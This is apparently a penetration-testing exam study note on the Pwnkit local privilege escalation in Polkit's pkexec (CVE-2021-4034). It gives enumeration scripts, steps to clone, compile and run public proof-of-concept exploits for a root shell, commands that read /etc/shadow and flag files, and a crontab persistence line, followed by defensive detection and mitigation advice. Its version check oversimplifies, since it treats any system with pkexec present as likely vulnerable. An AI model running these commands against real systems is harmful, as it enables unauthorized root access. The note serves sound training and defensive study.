---
tags:
  - cpts
  - penetration-testing
  - "Polkit/Pwnkit (CVE-2021-4034)"
date: "{{DATE}}"
status: complete
difficulty: intermediate
---

# Polkit/Pwnkit (CVE-2021-4034)

> **🎯 Objective:** Understand and exploit the CVE-2021-4034 vulnerability in Polkit to gain local privilege escalation.

---

## 📋 Overview

Polkit is a system service that allows unprivileged users to perform actions that require administrative privileges. The CVE-2021-4034 (Pwnkit) vulnerability exploits memory corruption in the `pkexec` command, leading to immediate root shell access on most Linux distributions.

**Key Concepts:**
- Polkit
- pkexec
- Memory Corruption

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Check for pkexec availability and version
which pkexec
pkexec --version

# Check polkit version
apt list --installed | grep polkit
rpm -qa | grep polkit
```

### Service-Specific Enumeration
```bash
#!/bin/bash
echo "=== POLKIT/PWNKIT VULNERABILITY CHECK ==="

echo "[+] pkexec availability:"
which pkexec 2>/dev/null && echo "pkexec found - potential CVE-2021-4034"

echo "[+] Polkit version:"
apt list --installed 2>/dev/null | grep polkit
rpm -qa 2>/dev/null | grep polkit

echo "[+] pkexec version:"
pkexec --version 2>/dev/null

echo "[+] Quick vulnerability test:"
if which pkexec >/dev/null 2>&1; then
    echo "[!] LIKELY VULNERABLE - pkexec present"
    echo "Download: https://github.com/arthepsy/CVE-2021-4034.git"
fi
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `pkexec` | SUID binary for privilege escalation |
| `/etc/polkit-1/rules.d/*` | Configuration files that might contain sensitive settings |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> pkexec | polkit | memory corruption | exploit
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Unpatched Polkit version | Immediate root access | Critical |

### Misconfiguration Checklist
- [ ] SUID binary `pkexec` is present and unpatched
- [ ] No monitoring or logging for pkexec usage
- [ ] Lack of patch management for polkit

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Pwnkit Exploit
```bash
# Download exploit
git clone https://github.com/arthepsy/CVE-2021-4034.git
cd CVE-2021-4034

# Compile and execute the exploit
gcc cve-2021-4034-poc.c -o poc
./poc  # Immediate root shell
```

### Attack Vector 2: Alternative Exploits
```bash
# Other Pwnkit implementations
git clone https://github.com/berdav/CVE-2021-4034.git
git clone https://github.com/joeammond/CVE-2021-4034-PoC.git
git clone https://github.com/Almorabea/Polkit-exploit.git
```

### Attack Vector 3: Manual Exploitation (Advanced)
```bash
# Basic exploitation concept
# 1. Trigger memory corruption in pkexec argv[0]
# 2. Control execution flow to execute arbitrary code as root

# Example steps:
# 1. Identify vulnerable version of polkit
# 2. Craft malicious input for argv[0] to trigger vulnerability
# 3. Execute crafted command to gain root access
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Read flag or sensitive files
cat /root/flag.txt
ls -la /etc/shadow
```

### Persistence & Lateral Movement
```bash
# Create a cron job for persistence
echo "*/5 * * * * /usr/bin/pkexec --user root whoami > /tmp/rootcheck" | crontab -
```

---

## 🗺️ Exam Mental Model

```text
Polkit -> pkexec -> Memory Corruption (CVE-2021-4034) -> Root Shell
```

> [!SUCCESS] Polkit/Pwnkit Rule of Thumb
> Always check for the presence and version of `pkexec` to identify potential vulnerabilities.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Exploitation via pkexec | Monitor `/usr/bin/pkexec` usage with auditd | Patch polkit to latest version |
| Memory corruption in pkexec | Use EDR tools for memory integrity checks | Disable SUID on `pkexec` if not needed |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Polkit's `pkexec` is a critical binary for privilege escalation.
> 2. The CVE-2021-4034 vulnerability can be exploited to gain root access on most Linux distributions.
> 3. Always check and patch polkit to mitigate this risk.

---

## 🔗 Related Topics

- [[Linux Privilege Escalation]]
- [[SUID Binaries]]
- [[Memory Corruption]]

---

## 🧪 Practice

- [ ] HTB Room: Polkit
- [ ] CTF Challenge: Pwnkit Exploit
- [ ] Reproduce exploit manually without tools